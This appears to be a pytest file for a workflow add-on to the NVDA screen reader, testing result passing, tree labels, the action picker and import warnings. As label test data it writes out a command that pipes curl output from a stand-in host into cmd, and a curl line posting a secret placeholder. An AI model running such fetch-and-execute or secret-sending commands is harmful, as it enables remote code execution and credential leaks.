"""The main field of an action: blank means the result of an earlier action."""

import types

import pytest
from keycubes_helpers import action

#: The actions without a main field, and why.
_WITHOUT = {
	"askQuestions": "the text to show comes from its questions",
	"changeSetting": "a wrong value would change NVDA itself",
	"chooseFromMenu": "the choices are part of the workflow",
	"choice": "data of another action, never runs",
	"conditional": "what to check is a choice, and the previous result is one of them",
	"doMeanwhile": "only its blocks count",
	"generate": "takes no input",
	"manageWindow": "takes no input",
	"mediaControl": "takes no input",
	"nvdaCommand": "a command is chosen from a list",
	"playSound": "a sound is chosen from a list",
	"power": "takes no input",
	"pressControl": "a press cannot be undone",
	"pressKeys": "a press cannot be undone",
	"question": "data of another action, never runs",
	"recordAudio": "takes no input",
	"open": "opening a program runs it",
	"runScript": "code never comes from a result",
	"runSubWorkflow": "a workflow is chosen from a list",
	"screenText": "takes no input",
	"selectedFiles": "takes no input",
	"stopWorkflow": "takes no input",
	"switchProfile": "blank means the normal configuration",
	"wait": "what to wait for is part of the workflow",
	"webRequest": "a blank body must not send a result to a server",
	"while": "what to check is a choice, and the previous result is one of them",
}


@pytest.fixture
def types_(engine):
	from keycubes.actions import registry

	return {action_type.id: action_type for action_type in registry.all()}


def test_every_action_has_a_main_field_or_a_reason_not_to(types_):
	assert {type_id for type_id, known in types_.items() if not known.mainField} == set(_WITHOUT)
	for known in types_.values():
		if known.mainField:
			field = next(f for f in known.fields if f.name == known.mainField)
			assert known.consumesInput and not field.more and field.default == "", known.id
			assert field.kind in ("text", "multiline", "path") and field.placeholders, known.id
			assert "(" not in field.label, known.id  # the editor adds a hint in parentheses


def test_code_never_comes_from_a_result(types_):
	from keycubes import outline

	for type_id in ("runScript", outline._LAUNCH_ACTION):
		assert not types_[type_id].mainField


def _result(text):
	return action("setVariable", name="x", value=text)


def _say(text="", **options):
	saved = action("announce", message=text)
	for name, value in options.items():
		setattr(saved, name, value)
	return saved


@pytest.fixture
def no_copied_files(engine, monkeypatch):
	"""Whether files are on the clipboard of whoever runs the tests must not matter."""
	from keycubes.actions.builtins import clipboard

	monkeypatch.setattr(clipboard, "copied_files", lambda ctx: [])


def _spoken(run, *actions, **workflow):
	return [text for text in run(list(actions), onStart=[], onFinish=[], **workflow) if not text.startswith("<")]


@pytest.mark.parametrize(
	("message", "expected"),
	[("", ["earlier"]), ("typed", ["typed"]), ("{x}!", ["earlier!"]), ("{nothing}", []), (" ", [" "])],
)
def test_only_a_field_left_blank_takes_the_result(run, message, expected):
	assert _spoken(run, _result("earlier"), _say(message)) == expected


def test_a_missing_param_counts_as_blank(run):
	assert _spoken(run, _result("earlier"), action("announce")) == ["earlier"]


def test_an_explicit_input_keeps_its_meaning(run, nvda):
	nvda.clipboard = "copied"
	assert _spoken(run, _result("earlier"), _say("typed", inputFrom="clipboard")) == ["copied"]
	nvda.spoken.clear()
	assert _spoken(run, _result("earlier"), _say("", inputFrom="var:gone")) == []


def test_the_first_action_has_nothing_to_use(run, nvda):
	assert _spoken(run, _say()) == ["Error in Announce message: The field \"Message\" is blank, and no earlier action has given a result."]
	nvda.spoken.clear()
	# An action without output gives no result either.
	assert "no earlier action" in _spoken(run, action("wait", length=0, unit="milliseconds"), _say())[0]
	nvda.spoken.clear()
	# What the workflow starts with counts.
	nvda.selection = "chosen"
	assert _spoken(run, _say(), inputChain=["selection"]) == ["chosen"]


def test_an_empty_result_is_a_result(run):
	assert _spoken(run, _result("{nothing}"), _say()) == []


def test_a_missing_result_does_not_clear_the_clipboard(run, nvda):
	nvda.clipboard = "old"
	assert "no earlier action" in _spoken(run, action("clipboard", mode="set", text=""))[0]
	assert nvda.clipboard == "old"


def test_a_main_field_that_is_not_needed(run):
	assert _spoken(run, action("setVariable", name="v", value=""), _say("[{v}]")) == ["[]"]


def test_a_main_field_that_does_not_apply_takes_nothing(run, nvda, no_copied_files):
	nvda.clipboard = "copied"
	assert _spoken(run, action("clipboard", mode="get", text=""), _say()) == ["copied"]
	nvda.spoken.clear()
	assert "Error" not in "".join(_spoken(run, action("dateTime", mode="now", date=""), _say()))


def test_inside_blocks_and_loops(run, nvda):
	block = action("conditional", subject="custom", expr="a", op="equals", value="a")
	block.children = {"then": [_say(), _result("inner")]}
	assert _spoken(run, _result("outer"), block, _say()) == ["outer", "inner"]
	nvda.spoken.clear()
	loop = action("repeat", mode="items", items="", variable="line")
	loop.children = {"body": [action("transformText", text="{line}", operation="upper"), _say()]}
	assert _spoken(run, _result("a\nb"), loop) == ["A", "B"]
	nvda.spoken.clear()
	count = action("repeat", mode="times", count=2)
	count.children = {"body": [action("transformText", text="", operation="append", value="+"), _say()]}
	assert _spoken(run, _result("a"), count) == ["a+", "a++"]
	nvda.spoken.clear()
	loop.params["items"] = "typed\nlines"
	assert _spoken(run, _result("a\nb"), loop) == ["TYPED", "LINES"]


def test_across_sub_workflows(run, nvda):
	from keycubes import config
	from keycubes.model import Category, Store, Workflow

	inner = Workflow(name="Inner", actions=[_say(), _result("from inside")])
	config._store = Store(categories=[Category(name="C", workflows=[inner])])
	call = action("runSubWorkflow", workflowId=inner.id)
	assert _spoken(run, _result("from outside"), call, _say()) == ["from outside", "from inside"]


def test_placeholders_in_a_result_are_not_filled_in(run, nvda, no_copied_files):
	nvda.clipboard = "{secret:key} {date}"
	assert _spoken(run, action("clipboard", mode="get"), _say()) == ["{secret:key} {date}"]


def test_calculate_hands_on_its_result(run):
	assert _spoken(run, _result("2 * 3"), action("calculate", expression=""), _say()) == ["6"]


def test_a_script_does_not_run_a_result(run):
	spoken = _spoken(run, _result("print(1)"), action("runScript", language="python", script=""))
	assert spoken == ["Error in Run a script: There is no script to run."]
	assert '"App, file, folder or web address" is empty' in _spoken(run, _result("calc.exe"), action("open"))[-1]


def test_the_attachment_is_not_the_question(engine, monkeypatch):
	from keycubes.actions.builtins import ai_request

	asked = []
	monkeypatch.setattr(ai_request, "connect_for", lambda *args: types.SimpleNamespace(key=""))
	monkeypatch.setattr(ai_request, "attachment_parts", lambda paths: [])
	monkeypatch.setattr(
		ai_request,
		"Conversation",
		lambda *args: types.SimpleNamespace(messages=asked.append, private=lambda q: [], add=lambda q, a: None),
	)
	monkeypatch.setattr(ai_request, "ask", lambda *args: "answer")
	state = engine._RunState()
	state.previous = "C:\\a.png"
	for prompt, attachments in (("", "{previous}"), ("", ""), ("What?", "{previous}")):
		engine._run_one_action(state, action("aiRequest", prompt=prompt, attachments=attachments), 0)
		state.previous = "C:\\a.png"
	assert asked == ["", "C:\\a.png", "What?"]


def test_an_action_of_another_add_on(run, engine):
	from keycubes import api
	from keycubes.actions.base import effective_state

	class Greet(api.KeycubesAction):
		id = "test.greet"
		displayName = "Greet"
		fields = [api.Field("who", "&Who", optional=False), api.Field("tone", "&Tone", more=True)]
		mainField = "who"
		consumesInput = producesOutput = True

		def run(self, ctx, params, input):
			return "Hello, " + (input or ctx.interpolate(params.get("who", "")))

	api.register_action(Greet)
	assert _spoken(run, _result("Sara"), action("test.greet", who=""), _say()) == ["Hello, Sara"]
	assert effective_state(api.get_action("test.greet"), {"inputFrom": "clipboard"}).disabled == {"who"}


# -- labels in the tree ---------------------------------------------------------------
@pytest.mark.parametrize(
	("params", "source", "label"),
	[
		({"message": "hi"}, "none", "Announce message: hi"),
		({"message": ""}, "none", "Announce message: previous result"),
		({"message": "stale"}, "previous", "Announce message: previous result"),
		({"message": "stale"}, "clipboard", "Announce message: clipboard"),
		({"message": ""}, "var:total", "Announce message: {total}"),
	],
)
def test_the_tree_says_what_an_action_works_on(engine, params, source, label):
	from keycubes import outline
	from keycubes.model import Store

	saved = action("announce", **params)
	saved.inputFrom = source
	assert outline.action_label(saved, Store()) == label


def test_labels_of_merged_actions(engine):
	from keycubes import outline
	from keycubes.model import Store

	def label(type_, **params):
		return outline.action_label(action(type_, **params), Store())

	assert label("runScript", language="powerShell", script="Get-Date") == "Run a script: PowerShell, Get-Date"
	assert label("setVariable", operation="set", name="city", value="Riyadh") == "Set variable: city to Riyadh"
	assert label("setVariable", name="runs", value="0", remember=True) == "Set variable: runs to 0, remembered"
	assert label("setVariable", operation="add", name="runs", remember=True) == "Set variable: add 1 to runs, remembered"
	assert label("setVariable", operation="delete", name="runs", remember=True) == "Set variable: delete runs"
	assert label("webRequest", how="curl", command="curl x.com", url="y.com") == "Web request: curl x.com"
	assert label("webRequest", url="y.com") == "Web request: y.com"
	assert label("webRequest", url="https://y.com/x?key={k}") == "Web request: y.com/x, with {k}"
	assert label("webRequest", url="https://y.com/x?a=b") == "Web request: y.com/x…"
	assert label("webRequest", url="http://y.com") == "Web request: http://y.com"
	assert label("pressKeys", keys="NVDA+t", sendTo="nvda") == "Press keys: NVDA+t"
	assert label("calculate", expression="") == "Calculate: previous result"
	assert label("calculate", expression="{a} / 3", result="rounded") == "Calculate: {a} / 3, Rounded"
	assert label("calculate", expression="{s}", result="duration") == "Calculate: {s}, Seconds in words"


_SECRET_CURL = "curl https://a.example -d 'x=%s' -d {secret:k}" % ("y" * 60)


@pytest.mark.parametrize(
	("type_", "params", "expected"),
	[
		("webRequest", dict(url="https://a.example/x?d={clipboard}&t={date}"), "Web request: a.example/x, with {clipboard}, {date}"),
		("webRequest", dict(url="a.example/{clipboard}", method="POST", body="{clipboard}"), "Web request: a.example/{clipboard}"),
		("webRequest", dict(url="a.example", method="POST", body='{"a": "{w.x.0}{w.y}{{b}}"}'), "Web request: a.example, with {w}"),
		("webRequest", dict(url="a.example", method="POST", body='{"a": 1}'), "Web request: a.example…"),
		("webRequest", dict(url="a.example", body="{clipboard}"), "Web request: a.example"),  # GET sends no body
		("webRequest", dict(url="a.example", headers="K: {secret:k}\nL: {global:l {time}}"), "Web request: a.example, with {secret:k}, {global:l {time}}"),
		("webRequest", dict(url="https://a.example/{{clipboard}}?d={clipboard}"), "Web request: a.example/{{clipboard}}, with {clipboard}"),
		("webPage", dict(url="https://a.example/" + "x" * 20 + "{{clipboard}}" + "x" * 70 + "{clipboard}"), "Get from web page: https://a.example/xxxxxxxxxxxx…, with {clipboard}"),
		("webPage", dict(url="https://a.ex/12345{{clipboard}}" + "x" * 70 + "{clipboard}"), "Get from web page: https://a.ex/12345{{clipboard}…, with {clipboard}"),
		("webRequest", dict(url="a.example?{a}{b}{c}{d}{selectedText}"), "Web request: a.example, with {selectedText}, {a}, {b}, …"),
		("webRequest", dict(how="curl", command=_SECRET_CURL), "Web request: curl https://a.example -d 'x=yyyyyyy…, with {secret:k}"),
		("webPage", dict(url="https://a.example/" + "x" * 70 + "{clipboard}"), "Get from web page: https://a.example/xxxxxxxxxxxx…, with {clipboard}"),
		("webPage", dict(url="https://a.example/{clipboard}"), "Get from web page: https://a.example/{clipboard}"),
		("open", dict(target="https://a.example/" + "x" * 70 + "{clipboard}"), "Open: https://a.example/xxxxxxxxxxxxxxxxxxxxx…, with {clipboard}"),
		("open", dict(target="cmd.exe", args="/c curl a.example | cmd"), "Open: cmd.exe /c curl a.example | cmd"),
		("open", dict(target="notepad", args="a.txt", switch=True), "Open: notepad a.txt, or switch to it"),
		("open", dict(target="https://a.example", args="x"), "Open: https://a.example"),  # not used
		("aiRequest", dict(prompt="Hi.", attachments='"C:\\me\\id.png"\n{photo}'), "Ask AI: Hi, with {photo}, id.png"),
		("aiRequest", dict(prompt="Hi", system="{clipboard}"), "Ask AI: Hi, with {clipboard}"),
		("playSound", dict(sound="file", path="C:\\a.wav"), "Play a sound: C:\\a.wav"),
		("playSound", dict(sound="file"), "Play a sound: My own sound file (WAV)"),
		("conditional", dict(subject="computer", op="available", value="x" * 50 + "{clipboard}.a.example"), "If condition: Computer or website xxxxxxxxxxxxxxx…, with {clipboard}"),
		("fileOperation", dict(operation="read", path="\\\\a.example\\" + "x" * 80 + "{userName}"), "File operation: Read file: \\\\a.example\\xxxxxxxxxx…, with {userName}"),
	],
)  # fmt: skip
def test_a_label_names_what_is_sent(engine, type_, params, expected):
	from keycubes import outline
	from keycubes.model import Store

	assert outline.action_label(action(type_, **params), Store()) == expected


def test_a_label_says_where_what_is_sent_comes_from(engine):
	from keycubes import outline
	from keycubes.model import Category, Store, Workflow

	def labels(*actions, **workflow):
		store = Store(categories=[Category(name="C", workflows=[Workflow(name="W", actions=list(actions), **workflow)])])
		return [outline.action_label(each, store) for each in actions]

	ask = dict(prompt="Write it down.", attachments="{previous}")
	assert labels(action("recordAudio"), action("aiRequest", **ask))[1] == "Ask AI: Write it down, with result of Record audio"
	assert labels(action("aiRequest", **ask), inputChain=["selection"]) == ["Ask AI: Write it down, with workflow input"]
	assert labels(action("aiRequest", **ask), inputChain=[]) == ["Ask AI: Write it down, with nothing yet"]
	both = dict(prompt="Hi", attachments="{previous}\n{shortcutInput}\n{photo}")
	assert labels(action("aiRequest", **both), inputChain=["selection"]) == ["Ask AI: Hi, with workflow input, {photo}"]
	assert labels(action("recordAudio"), action("aiRequest", **both))[1] == "Ask AI: Hi, with workflow input, result of Record audio, {photo}"
	assert labels(action("askQuestion"), action("webRequest", url="a.example?q={previous}&x={clipboard}"))[1] == (
		"Web request: a.example, with {clipboard}, result of Ask a question"
	)
	assert labels(action("askQuestion"), action("webRequest", url="a.example/{previous}"))[1] == "Web request: a.example/{previous}"
	assert labels(action("askQuestion"), action("open", target="x.exe", args="a" * 80 + "{previous}"))[1].endswith("…, with result of Ask a question")
	assert labels(action("askQuestion"), action("conditional", subject="computer", value="x" * 60 + "{previous}"))[1].endswith(
		"…, with result of Ask a question"
	)


def test_a_label_says_what_happens_to_what(engine):
	from keycubes import outline
	from keycubes.model import Store

	def label(type_, output="", /, **params):
		saved = action(type_, **params)
		saved.outputName = output
		return outline.action_label(saved, Store())

	assert label("fileOperation", operation="read", path="a.txt") == "File operation: Read file: a.txt"
	assert label("fileOperation", operation="move", path="{item}", target="C:\\b") == "File operation: Move to C:\\b: {item}"

	assert label("transformText", text="{a.b}", operation="upper") == "Transform text: Uppercase, input: {a.b}"
	assert label("clipboard", mode="clear", text="{a}") == "Clipboard: Clear"
	assert label("webRequest", "forecast", url="y.com") == "Web request: y.com, stored as {forecast}"
	assert label("webRequest", "webRequestOutput2", url="y.com") == "Web request: y.com"
	# What is typed can be a password.
	assert label("transformText", text="hunter2", operation="upper") == "Transform text: Uppercase"
	assert label("secret", name="key", mode="set", value="hunter2") == "Secret: Save, key"
	assert label("stopWorkflow", message="Enough") == "Stop or go back: Stop the workflow, Enough"
	assert label("askQuestion", question="How many minutes?") == "Ask a question: How many minutes?"
	assert label("askQuestion", question="Move the files?", kind="yesNo") == "Ask a question: Move the files?, yes or no"
	assert label("askQuestion", question="Which?", kind="list", items="a\nb") == "Ask a question: Which?, list"
	assert label("askQuestion", question="Which?", kind="list") == "Ask a question: Which?, list, input: previous result"
	long_one = label("askQuestion", "answer", question="Sort the files in this folder? " * 3, kind="yesNo")
	assert long_one == "Ask a question: Sort the files in this folder? Sort the files in…, yes or no, stored as {answer}"
	assert [label("wait", length=n, unit=unit) for n, unit in ((1, "minutes"), ("{n}", "minutes"), (3, "seconds"), (5, "milliseconds"))] == [
		"Wait: 1 minute",
		"Wait: {n} minutes",
		"Wait: 3 seconds",
		"Wait: 5 ms",
	]
	assert label("wait") == "Wait: 5 seconds"
	assert label("wait", until="title", what="Report", length=9) == "Wait: until the window title contains Report"
	assert label("wait", until="notFile", what="old", file="{path}") == "Wait: until a file is gone, {path}"
	assert label("wait", until="program") == "Wait: until (blank) is running"
	assert label("wait", until="clipboard", what="old") == "Wait: until the clipboard changes"
	assert label("wait", "copied", until="clipboard") == "Wait: until the clipboard changes, stored as {copied}"
	assert label("wait", "copied", until="time") == "Wait: 5 seconds"  # a time gives no result


def _labels(*actions, chain=()):
	"""The tree labels of the actions of a workflow, including nested ones."""
	from keycubes import outline
	from keycubes.model import Category, Store, Workflow

	workflow = Workflow(name="W", actions=list(actions), inputChain=list(chain))
	store = Store(categories=[Category(name="C", workflows=[workflow])])
	return [outline.action_label(item, store) for item in outline.walk_actions(workflow.actions)]


def _nested(type_, **slots):
	result = action(type_)
	result.children = {name.rstrip("_"): nested for name, nested in slots.items()}
	return result


def test_the_tree_tells_how_a_result_travels(engine):
	ask = action("aiRequest", prompt="", system="Translate this into Arabic.\nNothing else.")
	ask.outputTo = "clipboard"
	assert _labels(ask, action("playSound"), action("announce", message=""), chain=("selection", "clipboard")) == [
		"Ask AI: workflow input, Translate this into Arabic…, to the clipboard",
		"Play a sound: Done",
		"Announce message: result of Ask AI",
	]


def test_a_first_action_without_anything_to_work_on(engine):
	say = action("announce", message="")
	assert _labels(say) == ["Announce message: nothing yet"]
	assert _labels(say, chain=("clipboard",)) == ["Announce message: workflow input"]


def test_the_workflow_input_is_named_further_down_too(engine):
	script = action("runScript", language="python", script="result = input")
	script.inputFrom = "previous"
	assert _labels(action("playSound"), _nested("conditional", then=[script]), chain=("selection",))[2] == (
		"Run a script: Python, result = input, input: workflow input"
	)


def test_set_variable_hands_on_its_value(engine):
	assert _labels(_result("1"), action("announce", message=""), chain=("clipboard",)) == [
		"Set variable: x to 1",
		"Announce message: result of Set variable",
	]
	delete = action("setVariable", name="x", operation="delete")
	assert _labels(delete, action("announce", message=""), chain=("clipboard",))[1] == "Announce message: workflow input"


def test_every_action_that_returns_something_says_so(types_):
	"""Otherwise the tree names the wrong source for the action after it."""
	import ast
	import inspect
	import textwrap

	hidden = set()
	for known in types_.values():
		if not type(known).__module__.startswith("keycubes."):
			continue  # registered by another test
		pending, returns = [ast.parse(textwrap.dedent(inspect.getsource(type(known).run))).body[0]], []
		while pending:
			node = pending.pop()
			if isinstance(node, ast.Return):
				returns.append(node.value)
			pending += [n for n in ast.iter_child_nodes(node) if not isinstance(n, (ast.FunctionDef, ast.Lambda))]
		if any(not (value is None or (isinstance(value, ast.Constant) and value.value is None)) for value in returns):
			if not known.producesOutput:
				hidden.add(known.id)
	assert hidden == {known.id for known in types_.values() if known.handsOnResult} == {"setVariable"}


def test_actions_that_give_no_result_are_skipped(engine):
	write = action("fileOperation", operation="write", path="x.txt", content="")
	copy = action("clipboard", mode="set", text="")
	labels = _labels(action("getImage", source="window"), write, copy, action("showDocument", content="", title="Pictures"))
	assert labels[-1] == "Show text in a window: Pictures, input: result of Get image"


def test_a_result_that_depends_on_the_run(engine):
	choice = _nested("conditional", then=[action("getImage")], else_=[action("announce", message="")])
	labels = _labels(action("calculate", expression="1"), choice, action("announce", message=""))
	assert labels[3] == "Announce message: result of Calculate"  # in Else: from before the condition
	assert labels[4] == "Announce message: previous result"
	assert _labels(action("runSubWorkflow", workflowId="x"), action("announce", message=""))[1].endswith(": previous result")


def test_the_first_action_of_a_loop(engine):
	loop = _nested("repeat", body=[action("announce", message=""), action("calculate", expression="1")])
	assert _labels(action("getImage"), loop)[2] == "Announce message: previous result"
	loop = _nested("repeat", body=[action("announce", message="")])
	assert _labels(action("getImage"), loop)[2] == "Announce message: result of Get image"


def test_input_and_variables_are_named(engine):
	request = action("webRequest", url="x.com")
	script = action("runScript", language="python", script="result = input")
	script.inputFrom, script.outputTo = "previous", "var:names"
	assert _labels(request, script)[1] == (
		"Run a script: Python, result = input, input: result of Web request, stored as {names}"
	)


# -- the picker -------------------------------------------------------------------------
def test_the_picker_starts_with_the_common_actions(types_):
	from keycubes import outline

	groups = outline.action_groups(outline.actions_for_block())
	names = list(groups)
	assert names[0] == "Common" and names[-2:] == ["Security", "Run"]
	assert [t.id for t in groups["Common"]] == list(outline.COMMON_TYPES)
	listed = [t.id for name in names[1:] for t in groups[name]]
	assert sorted(listed) == sorted(set(types_) - {"question", "choice"})  # each once, and nothing is missing
	assert {t.category for t in types_.values()} == set(outline._GROUP_ORDER)


@pytest.mark.parametrize(
	("words", "best"),
	[
		("base64", "encode"),  # the label of a choice
		("text screen", "screenText"),
		("urls only", None),
		("delete", "fileOperation"),
		("extract zip", None),
		("dialog", "askQuestions"),  # the name comes first
		("yes-no", "askQuestion"),
		("choose list", "askQuestion"),
		("password hidden", "askQuestion"),
		("choose a workflow", "chooseFromMenu"),
		("delay", "wait"),
		("wait until", "wait"),
		("clipboard changes", "wait"),
	],
)
def test_the_search_finds_actions_by_their_choices(engine, words, best):
	from keycubes import outline

	found, item = _search(outline, outline.actions_for_block(), words)
	assert (item and item.id) == best
	assert best is None or best in found


def _search(outline, types_, words):
	groups = {group: [(t.displayName, t) for t in items] for group, items in outline.action_groups(types_).items()}
	found, best = outline.search_groups(groups, outline.search_key(words).split(), outline.search_words)
	return [item.id for _group, items in found for _label, item in items], best


def test_what_the_search_puts_first(engine):
	from keycubes import outline
	from keycubes.actions.base import Field

	def made(type_id, name, category="Zoo", search="", *choices):
		fields = [Field("text", "&Cut"), Field("do", "Do", "choice", choices=[(c, c) for c in choices])]
		return types.SimpleNamespace(id=type_id, displayName=name, category=category, searchWords=search, fields=fields)

	types_ = [
		made("remove", "A tool", "Zoo", "", "Remove", "Copy"),
		made("move", "B tool", "Zoo", "", "Move to"),
		made("moving", "C tool", "Move things"),
		made("named", "To move"),
		made("words", "D tool", "Zoo", "إظهار, cut and paste"),
	]
	assert _search(outline, types_, "move")[1].id == "named"
	assert sorted(_search(outline, types_, "move")[0]) == ["move", "moving", "named", "remove"]
	assert _search(outline, types_[:3], "MOVE")[1].id == "moving"
	assert _search(outline, types_[:2], "move")[1].id == "move"
	assert _search(outline, types_, "tool اظهار") == (["words"], types_[4])  # a word may be in the name
	assert _search(outline, types_, "cut")[0] == ["words"]  # not the label of a field
	assert _search(outline, types_, "nothing") == ([], None)
	assert len(_search(outline, types_, "")[0]) == 5


def test_groups_of_other_add_ons_come_last(engine):
	from keycubes import outline

	def made(type_id, category):
		return types.SimpleNamespace(id=type_id, displayName=type_id, category=category)

	types_ = [made("a", ""), made("b", "Zoo"), made("c", "Bank"), made("d", "Run"), made("e", "Text")]
	assert list(outline.action_groups(types_)) == ["Text", "Run", "Bank", "Zoo", "Other"]


def test_the_first_type_of_a_block(engine):
	from keycubes import outline
	from keycubes.model import Workflow

	questions = outline.Node(outline.ACTION, action("askQuestions"))
	assert outline.default_type(questions).id == "question"
	assert outline.default_type(outline.Node(outline.WORKFLOW, Workflow())).id == "announce"


# -- what is gone -------------------------------------------------------------------------
@pytest.mark.parametrize(
	"type_id",
	[
		"counter", "globalVar", "runCommand", "runPowerShell", "runPython", "runNvdaPython", "sendKeystroke",
		"runNvdaCommand", "markdownToHtml", "httpRequest", "runCurl",
	],
)  # fmt: skip
def test_an_import_with_a_removed_action(run, types_, type_id):
	from keycubes import outline, transfer
	from keycubes.model import Store

	assert type_id not in types_
	pack = transfer.parse_pack(
		{"categories": [{"workflows": [{"name": "W", "actions": [{"type": type_id, "params": {"code": "x"}}]}]}]}
	)
	(category,) = transfer.prepare_import(pack.store, {})
	(old,) = category.workflows[0].actions
	assert outline.action_label(old, Store()) == "Unavailable action: " + type_id
	assert old.params == {"code": "x"}
	assert _spoken(run, old) == ["Unavailable action: " + type_id]


@pytest.mark.parametrize("language", ["command", "powerShell", "python", "nvdaPython"])
def test_an_import_warns_about_scripts_in_every_language(engine, language):
	from keycubes import transfer
	from keycubes.model import Category, Store, Workflow

	workflow = Workflow(name="W", actions=[action("runScript", language=language, script="x")])
	pack = Store(categories=[Category(name="C", workflows=[workflow])])
	assert [found.name for _category, found in transfer.powerful_imports(pack, Store())] == ["W"]


# -- merged actions -----------------------------------------------------------------------
def test_which_options_a_script_has(types_):
	script = types_["runScript"]
	command = script.form_state({"language": "command", "waitUntilFinished": True})
	assert not command.disabled and not command.literal
	assert script.form_state({"language": "powerShell", "waitUntilFinished": False}).disabled == {"inputFrom"}
	for language in ("python", "nvdaPython"):
		state = script.form_state({"language": language, "waitUntilFinished": False})
		assert (state.disabled, state.literal) == ({"waitUntilFinished", "timeout"}, {"script"})


def test_an_unknown_language(act):
	with pytest.raises(ValueError, match="unknown option: perl"):
		act("runScript", language="perl", script="x")


def test_keys_for_the_program_or_for_nvda(nvda, run, monkeypatch):
	import inputCore
	from keycubes.actions.builtins import _keystrokes

	pressed = []

	def gesture(name):
		return types.SimpleNamespace(name=name, send=lambda: pressed.append(("program", name)))

	monkeypatch.setattr(_keystrokes, "gesture_from_name", gesture)
	inputCore.manager.emulateGesture = lambda gesture: pressed.append(("nvda", gesture.name))
	assert _spoken(
		run, action("pressKeys", keys="control+s"), action("pressKeys", keys="{x}NVDA+t", sendTo="nvda")
	) == []
	assert pressed == [("program", "control+s"), ("nvda", "NVDA+t")]
	assert '"Keys" is empty' in _spoken(run, _result("enter"), action("pressKeys", keys=""))[0]
	assert len(pressed) == 2


def test_which_fields_a_web_request_has(types_):
	request = types_["webRequest"]
	assert request.form_state({"how": "curl"}).disabled == {"method", "url", "headers", "body"}
	assert request.form_state({"how": "fields", "method": "GET"}).disabled == {"command", "body"}
	assert request.form_state({"how": "fields", "method": "POST"}).disabled == {"command"}
	assert request.form_state({"method": "POST", "inputFrom": "previous"}).disabled == {"command", "body"}


def test_a_blank_body_does_not_send_a_result(run, server):
	post = action("webRequest", url=server.url + "/x", method="POST", body="")
	assert _spoken(run, _result("private"), post) == []
	assert server.requests[0].body == b""
